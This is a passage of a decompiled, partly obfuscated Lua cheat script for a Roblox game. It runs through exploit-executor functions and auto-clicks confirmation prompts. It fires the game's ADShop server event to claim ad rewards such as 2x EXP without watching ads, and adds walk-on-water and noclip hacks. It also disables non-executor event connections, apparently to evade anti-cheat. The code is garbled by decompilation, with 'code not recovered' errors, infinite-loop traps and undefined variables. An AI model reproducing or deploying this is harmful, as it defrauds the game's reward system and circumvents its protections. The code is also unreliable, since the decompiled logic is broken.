					local tweenGroundDeadzone = getgenv().TweenGroundDeadzone
					if tweenGroundDeadzone then
						if r2 <= tweenGroundDeadzone then
							return Vector3.new(r6.X, r5.Position.Y, r6.Z)
						end
					elseif r2 <= 2.5 then
						return Vector3.new(r6.X, r5.Position.Y, r6.Z)
					end
					return r6
				end
				return r6
			end
			return r6
		end
		getgenv().snapGroundY = snapGroundY
		local exclude = Enum.RaycastFilterType.Exclude
		OverlapParams.new().FilterType = exclude
		local r84 = function(r18)
			if r18 then
				if r18.Name == "layerPart" then
					local parent = r18.Parent
					if parent and parent.Name == "\183\189\190\190\163\224" then
						return true
					end
				end
				return false
			end
			return false
		end
		getgenv().OverrideType = r0
		getgenv().ForceDisableFastWalk = false
		task.spawn((function(upv2)
			return function(...)
				while task.wait(1) do
					if getgenv().AutoTitle then
						upv2()
						wait(1)
					end
				end
			end
		end)(r85))
		local r86_1 = (function(upv1, upv2)
			return function(...)
				local r6 = upv1:FindFirstChild("PlayerGui")
				local confirmationPrompt, r6_1, main, r10, r7, r9_4, r9_5, r10_1, r11_4, r8_4, r6_2, r7_1, r8_2, loopExit
				local function clickGuiButton()
					if not (r9_4:IsA("GuiButton")) then return end
					pcall(firesignal, r9_4.Activated)
					pcall(firesignal, r9_4.MouseButton1Click)
					r9_5, r10_1, r11_4 = ipairs({ r9_4.Activated, r9_4.MouseButton1Click, r9_4.MouseButton1Down })
					for _, r11_9 in r9_5, r10_1, r11_4 do
						r8_4 = function()
							for _, s4_1 in ipairs(getconnections(r11_9)) do
								s4_1:Fire()
							end
						end
						pcall(r8_4)
					end
					return 3, true
				end
				local function checkGuiObject()
					main = r6_1:FindFirstChild("Main")
					if main and main:IsA("GuiObject") and not main.Visible then
						return 3, false
					end
				end
				if r6 then
					confirmationPrompt = r6:FindFirstChild("ConfirmationPrompt", true)
					if confirmationPrompt then
						r6_1 = confirmationPrompt
					else
						r6_1 = r6:FindFirstChild("ConfirmationPrompt")
						if not r6_1 then
							return false
						end
					end
					if r6_1:IsA("GuiObject") and not r6_1.Visible then
						local exitBranch, v1 = checkGuiObject()
						if exitBranch == 3 then
							return v1
						end
					end
					r10 = r6_1:FindFirstChild("Main")
					r10 = r10 or r6_1
					r7 = r10:FindFirstChild("OptionsFrame") or r10:FindFirstChild("Options") or r10
					r9_4 = r7:FindFirstChild("Accept")
					if r9_4 then
						local exitBranch, v1 = clickGuiButton()
						if exitBranch == 3 then
							return v1
						end
					else
						r9_4 = r7:FindFirstChild("Yes")
						if r9_4 then
							local exitBranch, v1 = clickGuiButton()
							if exitBranch == 3 then
								return v1
							end
						else
							r9_4 = r7:FindFirstChild("Confirm")
							if r9_4 then
								local exitBranch, v1 = clickGuiButton()
								if exitBranch == 3 then
									return v1
								end
							else
								r6_2, r7_1, r8_2 = ipairs(r6_1:GetDescendants())
								for _, r8_3 in r6_2, r7_1, r8_2 do
									if not (r8_3:IsA("GuiButton")) then continue end
									if r8_3.Name:lower():find("accept") then
										r9_4 = r8_3
										break
									end
									if r8_3.Name:lower():find("yes") then
										r9_4 = r8_3
										break
									end
									if r8_3.Name:lower():find("confirm") then
										r9_4 = r8_3
										break
									end
								end
								if r9_4 then
									local exitBranch, v1 = clickGuiButton()
									if exitBranch == 3 then
										return v1
									end
								end
							end
						end
					end
					return false
				else
					r6 = upv2
					if r6 then
						confirmationPrompt = r6:FindFirstChild("ConfirmationPrompt", true)
						if confirmationPrompt then
							r6_1 = confirmationPrompt
						else
							r6_1 = r6:FindFirstChild("ConfirmationPrompt")
							if not r6_1 then
								return false
							end
						end
						if r6_1:IsA("GuiObject") and not r6_1.Visible then
							local exitBranch, v1 = checkGuiObject()
							if exitBranch == 3 then
								return v1
							end
						end
						r10 = r6_1:FindFirstChild("Main")
						r10 = r10 or r6_1
						r7 = r10:FindFirstChild("OptionsFrame") or r10:FindFirstChild("Options") or r10
						r9_4 = r7:FindFirstChild("Accept")
						if r9_4 then
							local exitBranch, v1 = clickGuiButton()
							if exitBranch == 3 then
								return v1
							end
						else
							r9_4 = r7:FindFirstChild("Yes")
							local function runGetconnections()
								if r9_4:IsA("GuiButton") then
									pcall(firesignal, r9_4.Activated)
									pcall(firesignal, r9_4.MouseButton1Click)
									r9_5, r10_1, r11_4 = ipairs({ r9_4.Activated, r9_4.MouseButton1Click, r9_4.MouseButton1Down })
									for _, r11_9 in r9_5, r10_1, r11_4 do
										r8_4 = function()
											for _, s4_1 in ipairs(getconnections(r11_9)) do
												s4_1:Fire()
											end
										end
										pcall(r8_4)
									end
									return true
								end
								return false
							end
							if r9_4 then
								return runGetconnections()
							end
							r9_4 = r7:FindFirstChild("Confirm")
							if r9_4 then
								return runGetconnections()
							end
							r6_2, r7_1, r8_2 = ipairs(r6_1:GetDescendants())
							for _, r8_3 in r6_2, r7_1, r8_2 do
								if not (r8_3:IsA("GuiButton")) then continue end
								if r8_3.Name:lower():find("accept") then
									r9_4 = r8_3
									break
								elseif r8_3.Name:lower():find("yes") then
									r9_4 = r8_3
									break
								elseif r8_3.Name:lower():find("confirm") then
									r9_4 = r8_3
									break
								end
							end
							if r9_4 then
								return runGetconnections()
							end
						end
						return false
					end
				end
				return false
			end
		end)(r22, r135)
		r6_81 = getgenv()
		r2_190 = getgenv().AdProducts
		if not (r2_190) then
			r2_190 = {}
			r2_190[1] = "2x EXP (5 Minutes)"
			r2_190[2] = "2x Drop Rates (5 Mins)"
			r800001_3 = bit32.bxor(r800001_4, 743472548)
		end
		r6_81.AdProducts = r2_190
		r2_191 = getgenv()
		r4_112 = getgenv().AdPlacements
		if not (r4_112) then
			if game.GameId == 2097989947 then
				error("code not recovered")
			end
			r4_112 = {
				["2x EXP (5 Minutes)"] = "536248645108658",
				["2x Drop Rates (5 Mins)"] = "600025169914931",
				["Race Reroll x1"] = "250356898332440",
			}
		end
		r2_191.AdPlacements = r4_112
		r2_192 = getgenv()
		r4_113 = getgenv().AdProductFallback
		if not (r4_113) then
			r4_113 = {
				["2x EXP (5 Minutes)"] = 3457788725,
				["2x Drop Rates (5 Mins)"] = 3457789187,
			}
			r800001_3 = bit32.bxor(r1_5, 980960118)
		end
		r2_192.AdProductFallback = r4_113
		getgenv().AdsFired = 0
		getgenv().AdRate = getgenv().AdRate or 10
		local r88 = (function(upv1, upv2)
			return function(r22)
				if upv1 == nil then
					pcall(function()
						upv1 = require(upv2:WaitForChild("Modules"):WaitForChild("\193\250\243\224\247\246"):WaitForChild("Marketplace"):WaitForChild("Products"))
					end)
					if upv1 == nil then
						upv1 = false
					end
				end
				local r1 = nil
				if upv1 then
					pcall(function()
						r1 = upv1:GetProductIdByPlace(r22)
					end)
				end
				local r2 = tonumber(r1)
				if r2 then
					return r2
				end
				return getgenv().AdProductFallback[r22]
			end
		end)(r87, r130)
		getgenv().ClaimAd = (function(upv1, upv3)
			return function(r23)
				local r1 = upv1(r23)
				local r2 = getgenv().AdPlacements[r23]
				if not r1 or not r2 then
					return false
				end
				local r3 = pcall(function()
					upv3:WaitForChild("Events"):WaitForChild("ADShop"):FireServer(r1, r2)
				end)
				if r3 then
					getgenv().AdsFired = (getgenv().AdsFired or 0) + 1
					return r3
				end
				return r3
			end
		end)(r88, r130)
		r800002_4 = r800002_3 + r800001_3
		getgenv().AdUseModule = getgenv().AdUseModule ~= false
		getgenv().AdOpenWait = getgenv().AdOpenWait or 0.5
		getgenv().AdClickGap = getgenv().AdClickGap or 0.3
		getgenv().AdsClicked = 0
		local r90_3 = (function(upv1, upv2)
			return function(...)
				if upv1 == nil then
					upv1 = false
					pcall(function()
						local guis = upv2:WaitForChild("Modules"):WaitForChild("Client"):WaitForChild("UIController"):WaitForChild("Guis")
						upv1 = require(guis:WaitForChild("Core"):WaitForChild("Shop"))
					end)
				end
				local r4 = upv1
				if upv1 then
					return r4
				end
				return nil
			end
		end)("[  ERROR  ]", r130)
		local r91 = (function(upv1)
			return function(...)
				local r2 = {}
				pcall(function()
					local shop = upv1.PlayerGui:FindFirstChild("Shop")
					if not (shop) then return end
					local main = shop:FindFirstChild("Main")
					if not (main) then return end
					local list = main:FindFirstChild("List")
					if list then
						local aDShop = list:FindFirstChild("ADShop")
						if aDShop then
							for _, s4_2 in ipairs(aDShop:GetChildren()) do
								local main = s4_2:FindFirstChild("Main")
								if main then
									local button = main:FindFirstChild("Button")
									if button and button:IsA("GuiButton") then
										r2[#r2 + 1] = button
									end
								end
							end
							return
						end
					end
					return
				end)
				return r2
			end
		end)(r22)
		local r92 = function(r31)
			local r10 = false
			for _, r4_1 in ipairs({ r31.Activated, r31.MouseButton1Click, r31.MouseButton1Down }) do
				pcall(function()
					for _, s6_1 in ipairs(getconnections(r4_1)) do
						s6_1:Fire()
						r10 = true
					end
				end)
			end
			return r10
		end
		getgenv().ClaimAdsByModule = (function(upv1, upv2, upv4, upv5)
			return function(...)
				local r7 = upv1()
				if not r7 then
					local r1 = upv2(2148) > 6684
					;(nil )("function", nil)
					if r1 then
						return false
					end
					while true do
					end
				end
				local r9 = false
				pcall(function()
					r9 = r7["jHG~H]JAhM"](r7)
				end)
				if not r9 then
					return false
				end
				pcall(function()
					r7:OpenADShop()
				end)
				task.wait(getgenv().AdOpenWait or 0.5)
				local r4 = 0
				for _, r3 in ipairs(upv4()) do
					if upv5(r3) then
						r4 += 1
						getgenv().AdsClicked = (getgenv().AdsClicked or 0) + 1
						task.wait(getgenv().AdClickGap or 0.3)
					end
				end
				return r4 > 0
			end
		end)(r90, r163, r91, r92)
		local r3_128 = function(...)
			local r2 = 1
			while task.wait(getgenv().AdRate or 10) do
				if not (getgenv().autoad and not (getgenv().AdUseModule and getgenv().ClaimAdsByModule())) then continue end
				local r4_1 = getgenv().AdProducts or {}
				if #r4_1 ~= 0 then
					if #r4_1 < r2 then
						r2 = 1
					end
					getgenv().ClaimAd(r4_1[r2])
					r2 += 1
				end
			end
		end
		task.spawn(r3_128)
		local r93 = function(r18)
			local r7 = {}
			for _, r4 in ipairs(getconnections(r18)) do
				if r4.Function and NTKDKHTRUB(r4.Function) and not is_synapse_function(r4.Function) then
					r4:Disable()
					table.insert(r7, r4)
				end
			end
			return r7
		end
		r800002_5 = r800002_4 // 6
		if getgenv().OceanPathVer == 2 then
			error("code not recovered")
		end
		getgenv().OceanPath = r0
		getgenv().OceanFallbackPaths = r0
		getgenv().OceanPathVer = 2
		getgenv().OceanPath = getgenv().OceanPath or { "Ocean", "OceanMeshes" }
		r2_198 = getgenv()
		r140 = getgenv().OceanFallbackPaths or { { "Ocean" }, { "Env", "WaterStuff", "Ocean" } }
		r2_198.OceanFallbackPaths = r140
		r4_118 = getgenv()
		local r2_199 = getgenv
		r800001_5 = bit32.bxor(r800001_3, 756403179)
		r2_200 = r2_199().WaterSurfaceCFrame
		if not (r2_200) then
			r2_200 = CFrame.new(-326.934845, -3.15842009, 117.919998, 1, 0, 0, 0, 1, 0, 0, 0, 1)
			r1_5 = r1_5 + r800002_5 + 3636982653
		end
		r4_118.WaterSurfaceCFrame = r2_200
		r2_201 = getgenv()
		r4_119 = getgenv().WaterLevelY
		if not (r4_119) then
			r4_119 = getgenv().WaterSurfaceCFrame.Position.Y
		end
		r2_201.WaterLevelY = r4_119
		r96_1 = (function(upv1)
			return function(...)
				local r9 = upv1(workspace, getgenv().OceanPath)
				if not r9 then
					local r5, r6, r7 = ipairs(getgenv().OceanFallbackPaths or {})
					local loopExit = nil
					for _, r7_1 in r5, r6, r7 do
						r9 = upv1(workspace, r7_1)
						if r9 then
							loopExit = 1
							break
						end
					end
					if loopExit ~= 1 and not r9 then
						return nil
					end
				end
				local oceanMeshes = r9:FindFirstChild("OceanMeshes")
				if oceanMeshes then
					return oceanMeshes
				end
				return r9
			end
		end)(0)
		getgenv().OceanTopY = r0
		r97 = function(...)
			local oceanTopY = getgenv().OceanTopY
			if type(oceanTopY) ~= "number" then
				return getgenv().WaterLevelY, "the hardcoded water level"
			end
			return oceanTopY, "the ocean"
		end
		local r98 = r96_1()
		r2_202 = getgenv()
		r4_120 = getgenv().OceanApplyRate or 0.1
	end
	r2_202.OceanApplyRate = r4_120
	task.spawn((function(upv1, upv2)
		return function(...)
			while true do
				local r2 = task.wait
				local r3 = getgenv().OceanApplyRate or 0.1
				local loopExit = nil
				local loopExit2 = nil
				local r3_1, r9, r3_2, r11, r12, r14, r2_1, r3_3, r4, r4_2
				local function fab_2()
					return function(arg1, s38)
						if not (s38:IsA("MeshPart")) then return end
						s38.CanCollide = r9
						if r11 then
							s38.CanTouch = true
							s38.CanQuery = true
						end
						local s1 = s38.Position.Y + s38.Size.Y / 2
						if r12 then
							if r12 < s1 then
								r12 = s1
								return
							end
							return
						end
						r12 = s1
						return
					end
				end
				local function updateOceanTopY()
					r11 = not getgenv().OceanFlagsRepaired
					r12 = nil
					r14 = fab_2()
					r14(329543683, upv1)
					r2_1, r3_3, r4 = ipairs(upv1:GetDescendants())
					for _, r4_1 in r2_1, r3_3, r4 do
						r14(329543683, r4_1)
					end
					getgenv().OceanTopY = r12
					if r11 then
						r4_2 = true
						getgenv().OceanFlagsRepaired = r4_2
					end
				end
				local function updateWaterOverrideType()
					r9 = getgenv().walkOnWater
					if getgenv().WaterOverride then
						r9 = getgenv().WaterOverrideType == "Collide"
					end
					r3_2 = "boolean"
					if not (type(r9) ~= r3_2) then
						r11 = not getgenv().OceanFlagsRepaired
						r12 = nil
						r14 = fab_2()
						r14(329543683, upv1)
						r2_1, r3_3, r4 = ipairs(upv1:GetDescendants())
						for _, r4_1 in r2_1, r3_3, r4 do
							r14(329543683, r4_1)
						end
						getgenv().OceanTopY = r12
						if r11 then
							r4_2 = true
							getgenv().OceanFlagsRepaired = r4_2
						end
					end
				end
				while r2(r3) do
					r3_1 = upv1
					if upv1 then
						if upv1.Parent then
							updateWaterOverrideType()
						else
							upv1 = upv2()
							if upv1 then
								loopExit2 = 3
								break
							end
							getgenv().OceanTopY = nil
						end
						r2 = task.wait
						r3 = getgenv().OceanApplyRate or 0.1
					elseif r3_1 then
						loopExit2 = 1
						break
					else
						upv1 = upv2()
						if not (upv1) then
							loopExit2 = 2
							break
						end
						r9 = getgenv().walkOnWater
						if getgenv().WaterOverride then
							r9 = getgenv().WaterOverrideType == "Collide"
						end
						r3_2 = "boolean"
						if not (type(r9) ~= r3_2) then
							updateOceanTopY()
						end
						r2 = task.wait
						r3 = getgenv().OceanApplyRate or 0.1
					end
				end
				if loopExit2 == 1 then
					loopExit = 1
				elseif loopExit2 == 2 then
					loopExit = 2
				elseif loopExit2 == 3 then
					while true do
						r9 = getgenv().walkOnWater
						if getgenv().WaterOverride then
							r9 = getgenv().WaterOverrideType == "Collide"
						end
						r3_2 = "boolean"
						if type(r9) ~= r3_2 then
							r2 = task.wait
							r3 = getgenv().OceanApplyRate
							if r3 then
								local loopExit3 = nil
								while r2(r3) do
									r3_1 = upv1
									if upv1 then
										if upv1.Parent then
											updateWaterOverrideType()
										else
											upv1 = upv2()
											if upv1 then
												loopExit3 = 3
												break
											end
											getgenv().OceanTopY = nil
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									elseif r3_1 then
										loopExit3 = 1
										break
									else
										upv1 = upv2()
										if not (upv1) then
											loopExit3 = 2
											break
										end
										r9 = getgenv().walkOnWater
										if getgenv().WaterOverride then
											r9 = getgenv().WaterOverrideType == "Collide"
										end
										r3_2 = "boolean"
										if not (type(r9) ~= r3_2) then
											updateOceanTopY()
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									end
								end
								if loopExit3 == 1 then
									loopExit = 1
									break
								elseif loopExit3 == 2 then
									loopExit = 2
									break
								elseif loopExit3 == 3 then
									continue
								end
							else
								r3 = 0.1
								local loopExit4 = nil
								while r2(r3) do
									r3_1 = upv1
									if upv1 then
										if upv1.Parent then
											updateWaterOverrideType()
										else
											upv1 = upv2()
											if upv1 then
												loopExit4 = 3
												break
											end
											getgenv().OceanTopY = nil
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									elseif r3_1 then
										loopExit4 = 1
										break
									else
										upv1 = upv2()
										if not (upv1) then
											loopExit4 = 2
											break
										end
										r9 = getgenv().walkOnWater
										if getgenv().WaterOverride then
											r9 = getgenv().WaterOverrideType == "Collide"
										end
										r3_2 = "boolean"
										if not (type(r9) ~= r3_2) then
											updateOceanTopY()
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									end
								end
								if loopExit4 == 1 then
									loopExit = 1
									break
								elseif loopExit4 == 2 then
									loopExit = 2
									break
								elseif loopExit4 == 3 then
									continue
								end
							end
						else
							r11 = not getgenv().OceanFlagsRepaired
							r12 = nil
							r14 = fab_2()
							r14(329543683, upv1)
							r2_1, r3_3, r4 = ipairs(upv1:GetDescendants())
							for _, r4_1 in r2_1, r3_3, r4 do
								r14(329543683, r4_1)
							end
							getgenv().OceanTopY = r12
							if r11 then
								r4_2 = true
								getgenv().OceanFlagsRepaired = r4_2
							end
							r2 = task.wait
							r3 = getgenv().OceanApplyRate
							if r3 then
								local loopExit5 = nil
								while r2(r3) do
									r3_1 = upv1
									if upv1 then
										if upv1.Parent then
											updateWaterOverrideType()
										else
											upv1 = upv2()
											if upv1 then
												loopExit5 = 3
												break
											end
											getgenv().OceanTopY = nil
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									elseif r3_1 then
										loopExit5 = 1
										break
									else
										upv1 = upv2()
										if not (upv1) then
											loopExit5 = 2
											break
										end
										r9 = getgenv().walkOnWater
										if getgenv().WaterOverride then
											r9 = getgenv().WaterOverrideType == "Collide"
										end
										r3_2 = "boolean"
										if not (type(r9) ~= r3_2) then
											updateOceanTopY()
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									end
								end
								if loopExit5 == 1 then
									loopExit = 1
									break
								elseif loopExit5 == 2 then
									loopExit = 2
									break
								elseif loopExit5 == 3 then
									continue
								end
							else
								r3 = 0.1
								local loopExit6 = nil
								while r2(r3) do
									r3_1 = upv1
									if upv1 then
										if upv1.Parent then
											updateWaterOverrideType()
										else
											upv1 = upv2()
											if upv1 then
												loopExit6 = 3
												break
											end
											getgenv().OceanTopY = nil
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									elseif r3_1 then
										loopExit6 = 1
										break
									else
										upv1 = upv2()
										if not (upv1) then
											loopExit6 = 2
											break
										end
										r9 = getgenv().walkOnWater
										if getgenv().WaterOverride then
											r9 = getgenv().WaterOverrideType == "Collide"
										end
										r3_2 = "boolean"
										if not (type(r9) ~= r3_2) then
											updateOceanTopY()
										end
										r2 = task.wait
										r3 = getgenv().OceanApplyRate or 0.1
									end
								end
								if loopExit6 == 1 then
									loopExit = 1
									break
								elseif loopExit6 == 2 then
									loopExit = 2
									break
								elseif loopExit6 == 3 then
									continue
								end
							end
						end
						break
					end
				end
				if loopExit == 1 then
					r9 = getgenv().walkOnWater
					if getgenv().WaterOverride then
						r9 = getgenv().WaterOverrideType == "Collide"
					end
					r3_2 = "boolean"
					if type(r9) ~= r3_2 then
						continue
					end
					r11 = not getgenv().OceanFlagsRepaired
					r12 = nil
					r14 = fab_2()
					r14(329543683, upv1)
					r2_1, r3_3, r4 = ipairs(upv1:GetDescendants())
					for _, r4_1 in r2_1, r3_3, r4 do
						r14(329543683, r4_1)
					end
					getgenv().OceanTopY = r12
					if r11 then
						r4_2 = true
						getgenv().OceanFlagsRepaired = r4_2
					end
					continue
				end
				if loopExit == 2 then
					getgenv().OceanTopY = nil
					continue
				end
				break
			end
		end
	end)(r98, r96))
	if getgenv().WaterPlaneHold ~= r0 then
		local waterPlaneHold = getgenv().WaterPlaneHold
		error("code not recovered")
	end
	getgenv().WaterPlaneHold = true
	local r2_205 = getgenv()
	r800001_6 = bit32.bor(r800001_5, r1_5)
	if r2_205.WaterPlaneOffset == 3 then
		error("code not recovered")
	end
	getgenv().WaterPlaneOffset = getgenv().WaterPlaneOffset or 8
	local r100_1 = (function(upv2, upv3, upv4)
		return function(r28, r29)
			local waterPlaneHold = getgenv().WaterPlaneHold
			if waterPlaneHold ~= false then
				if getgenv().WaterOverride ~= true then
					return false
				end
				if getgenv().WaterOverrideType ~= "Collide" then
					return false
				end
				if getgenv().IsStunnedOverride then
					return false
				end
				local r1 = not r28
				if r28 then
					r1 = not r28.Parent
					if r1 then
						if upv2(2409) <= 7228 then
							return false
						end
						while true do
						end
					end
				elseif r1 then
					if upv2(2409) <= 7228 then
						return false
					end
					while true do
					end
				end
				local humanoid = r28.Parent:FindFirstChildOfClass("Humanoid")
				if humanoid then
					if humanoid.Health <= 0 then
						return false
					end
					local r1_2, r3 = upv3()
					if type(r1_2) ~= "number" then
						return false
					end
					if r29 and r29 < r1_2 then
						return false
					end
					if waterPlaneHold ~= true and r3 == "the ocean" and not upv4() then
						return false
					end
					local r3_1 = r1_2 + (getgenv().WaterPlaneOffset or 3)
					if r3_1 <= r28.Position.Y then
						return false
					end
					local rotation = r28.CFrame.Rotation
					r28.CFrame = CFrame.new(r28.Position.X, r3_1, r28.Position.Z) * rotation
					local assemblyLinearVelocity = r28.AssemblyLinearVelocity
					if assemblyLinearVelocity.Y < 0 then
						r28.AssemblyLinearVelocity = Vector3.new(assemblyLinearVelocity.X, 0, assemblyLinearVelocity.Z)
						return true
					end
					return true
				end
				return false
			end
			return false
		end
	end)(r164, r97, r99)
	local r102_3 = (function(upv2, upv3)
		return function(r2, r3)
			local r5 = type(r2)
			if r5 then
				if r5 ~= "number" then
					return r2
				end
				if getgenv().WaterPlaneHold == false then
					return r2
				end
			end
			if getgenv().WaterOverride ~= true then
				if upv2 then
					return r2
				end
				return
			end
			if getgenv().WaterOverrideType ~= "Collide" then
				return r2
			end
			local r5_1 = upv3()
			if type(r5_1) ~= "number" then
				return r2
			end
			if r3 and r3 < r5_1 then
				return r2
			end
			local r3_2 = r5_1 + (getgenv().WaterPlaneOffset or 8)
			if r3_2 <= r2 then
				return r2
			end
			return r3_2
		end
	end)("DevConsoleWindow", r97)
	task.spawn((function(upv2)
		return function(...)
			local r13 = {}
			local r15 = true
			local r7 = {}
			local r18 = nil
			local r17
			while task.wait() do
				if not (upv2) then continue end
				local r20 = not getgenv().Noclip
				if getgenv().ForceNoClipReal then
					r20 = false
				end
				local r4, r5, r6
				local function checkBasePart()
					r15 = false
					table.clear(r13)
					r4, r5, r6 = ipairs(upv2:GetChildren())
					for _, r6_3 in r4, r5, r6 do
						if r6_3:IsA("BasePart") then
							r13[#r13 + 1] = r6_3
						end
					end
					r18 = nil
				end
				if upv2 ~= r17 then
					r17 = upv2
					r15 = true
					for _, r3_1 in ipairs(r7) do
						pcall(function()
							r3_1:Disconnect()
						end)
					end
					r7 = {}
					local r3_2 = upv2.ChildAdded:Connect(function()
						r15 = true
					end)
					local childRemoved = upv2.ChildRemoved
					local connect = childRemoved.Connect
					local r6_2 = function()
						r15 = true
					end
					r7[1] = r3_2
					local values = table.pack(connect(childRemoved, r6_2))
					table.move(values, 1, values.n, 2, r7)
					r18 = nil
					if r15 then
						checkBasePart()
					end
				elseif r15 then
					checkBasePart()
				end
				if not (r20 == false or r18 ~= r20) then continue end
				local r1_1 = 1
				local r2_1 = #r13
				local function setCanCollide()
					while true do
						r13[r1_1].CanCollide = r20
						if R_1 <= 0 then
							if v_1 >= q_1 then
								r1_1 = v_1
								continue
							end
							break
						end
						if v_1 <= q_1 then
							r1_1 = v_1
							continue
						end
						break
					end
				end
				if 1 <= 0 then
					if r1_1 >= r2_1 then
						setCanCollide()
					end
				elseif r1_1 <= r2_1 then
					setCanCollide()
				end
				r18 = r20
			end
		end
	end)(r23))
	r143_1 = workspace:WaitForChild("NPCs")
	local r103_2 = (function(upv1)
		return function(r13)
			if upv1(2800) > 448 then
				return r13.Name == "Fishman Karate User"
			end
			while true do
			end
		end
	end)(r166)
	r104_5 = function(arg1)
		return arg1.Name == "Yeti"
	end
	r105_2 = (function(upv1, upv2)
		return function(r7)
			if not (upv1(r7) or upv2(r7)) then return end
			if r7:FindFirstChild("Aggro") then
				return
			end
			local boolValue = Instance.new("BoolValue")
			boolValue.Name = "Aggro"
			boolValue.Value = false
			boolValue.Parent = r7
			boolValue:SetAttribute("LastAggro", 0)
			return
		end
	end)(r103, r104)
	for _, r52_4 in ipairs(r143_1:GetChildren()) do
		r105_2(r52_4)
	end
	local childAdded = r143_1.ChildAdded
	local r4_123 = function(...)
		task.wait(0.1)
		print(r37)
	end
	childAdded:Connect(r4_123)
	local r50_3 = function(...)
		local r1, r2, r3 = ipairs(r27)
		local gen41 = __astra_forgen(r1, r2, r3)
		for _, _, r3_1 in gen41 do
			while true do
				local parent = r3_1.Parent
				if parent then
					if (parent.Name ~= "Fishman Karate User") and (parent.Name ~= "Yeti") then
						break
					end
					local child = parent:FindFirstChild("Aggro")
					if child then
						child.Value = true
						child:SetAttribute("LastAggro", tick())
						local ok1, v1_2, v1_3 = gen41()
						if ok1 then
							r3_1 = v1_3
							continue
						end
						return
					end
					break
				end
				break
			end
		end
	end
	r69_1 = { Enabled = false }
	r69_1.Gyro = r0
	r69_1.Vel = r0
	r69_1.Conn = r0
	r69_1.ClimbStartTime = r0
	r69_1.ClimbTpUsed = r0
	local r51_4 = function(...)
		r47(r35)
	end
	local r52_5 = function(...)
		r47(false)
	end
	r106_2 = function(...)
		local character = r22.Character
		if character then
			local r2 = character:GetAttribute("SpeedBypass")
			local r3 = type(r2) == "number"
			if r3 then
				return r2 < 0
			end
			return r3
		end
		return false
	end
	r70_1 = function(...)
		r69.Attached = false
		r51(false)
		r69.Enabled = false
		local Character, humanoid
		if r69.Conn then
			r69.Conn:Disconnect()
			r69.Conn = nil
			if r69.Gyro then
				r69.Gyro:Destroy()
				r69.Gyro = nil
				if r69.Vel then
					r69.Vel:Destroy()
					r69.Vel = nil
				end
				r69.Enabled = false
				r69.ClimbStartTime = nil
				r69.ClimbTpUsed = nil
				getgenv().NoclipOverride = false
				getgenv().OverrideType = nil
				getgenv().WaterOverride = false
				if r51 then
					r30()
					r48()
					Character = r22.Character
					if Character then
						humanoid = Character:FindFirstChild("Humanoid")
						if humanoid then
							humanoid.PlatformStand = false
							humanoid.AutoRotate = true
							return
						end
					end
				end
				return
			end
			if r69.Vel then
				r69.Vel:Destroy()
				r69.Vel = nil
			end
			r69.Enabled = false
			r69.ClimbStartTime = nil
			r69.ClimbTpUsed = nil
			getgenv().NoclipOverride = false
			getgenv().OverrideType = nil
			getgenv().WaterOverride = false
			if not r51 then
				return
			end
			r30()
			r48()
			Character = r22.Character
			if not Character then
				return
			end
			humanoid = Character:FindFirstChild("Humanoid")
			if not humanoid then
				return
			end
			humanoid.PlatformStand = false
			humanoid.AutoRotate = true
		elseif r69.Gyro then
			r69.Gyro:Destroy()
			r69.Gyro = nil
			if r69.Vel then
				r69.Vel:Destroy()
				r69.Vel = nil
			end
			r69.Enabled = false
			r69.ClimbStartTime = nil
			r69.ClimbTpUsed = nil
			getgenv().NoclipOverride = false
			getgenv().OverrideType = nil
			getgenv().WaterOverride = false
			if not r51 then
				return
			end
			r30()
			r48()
			Character = r22.Character
			if not Character then
				return
			end
			humanoid = Character:FindFirstChild("Humanoid")
			if not humanoid then
				return
			end
			humanoid.PlatformStand = false
			humanoid.AutoRotate = true
		else
			if r69.Vel then
				r69.Vel:Destroy()
				r69.Vel = nil
			end
			r69.Enabled = false
			r69.ClimbStartTime = nil
			r69.ClimbTpUsed = nil
			getgenv().NoclipOverride = false
			getgenv().OverrideType = nil
			getgenv().WaterOverride = false
			if not r51 then
				return
			end
			r30()
			r48()
			local character = r22.Character
			if not character then
				return
			end
			local child = character:FindFirstChild("Humanoid")
			if not child then
				return
			end
			child.PlatformStand = false
			child.AutoRotate = true
		end
	end
	getgenv().StopCurrentTween = r70_1
	local r107_2 = (function(upv1)
		return function(arg1, arg2, arg3, arg4)
			local r29, r30, r31, r32, r13, r14, r6, r1, r2, r3, r15, r16, stateC9, stateT9, stateF9, r3_1, r34_1, humanoid, magnitude, r35_3
			r29 = arg1
			r30 = arg2
			r31 = arg3
			r32 = arg4
			r13 = math.huge
			r14 = math.huge
			if r29 and r31 then
				if r30 then
					r6 = r30:lower() or ""
				else
					r6 = ""
				end
				r1, r2, r3 = ipairs(r31:GetChildren())
				r15 = nil
				r16 = nil
				stateF9, stateT9, stateC9 = r1, r2, r3
				r2_1, r3_1 = stateF9(stateT9, stateC9)
				if r2_1 == nil then
					if r16 then
						return r16
					end
					return r15
				end
				stateC9 = r2_1
				if r3_1.Name == r30 then
				else
					local function computeResult4()
						while true do
							r2_1, r3_1 = stateF9(stateT9, stateC9)
							if r2_1 == nil then
								if r16 then
									return 3, r16
								end
								return 3, r15
							end
							stateC9 = r2_1
							if r3_1.Name == r30 then
								break
							else
								if r6 ~= "" then
									if string.find(r3_1.Name:lower(), r6, 1, true) then
										break
									else
										continue
									end
								else
									continue
								end
							end
						end
					end
					if r6 ~= "" then
						if string.find(r3_1.Name:lower(), r6, 1, true) then
						else
							local exitBranch, v1 = computeResult4()
							if exitBranch == 3 then
								return v1
							end
						end
					else
						local exitBranch, v1 = computeResult4()
						if exitBranch == 3 then
							return v1
						end
					end
				end
			else
				if upv1 >= 4229 then
					local exitBranch
					while true do
						if not (true) then
							exitBranch = 1
							break
						end
					end
					if exitBranch == 1 then
						return nil
					end
				else
					return nil
				end
			end
			while true do
				r34_1 = r3_1:FindFirstChild("HumanoidRootPart")
				if not (r34_1) then
					r34_1 = r3_1.PrimaryPart
				end
				humanoid = r3_1:FindFirstChildOfClass("Humanoid")
				if r34_1 then
					if humanoid then
						if humanoid.Health > 0 then
							magnitude = (r29.Position - r34_1.Position).Magnitude
							r35_3 = r3_1:FindFirstChild("Aggro")
							if r35_3 then
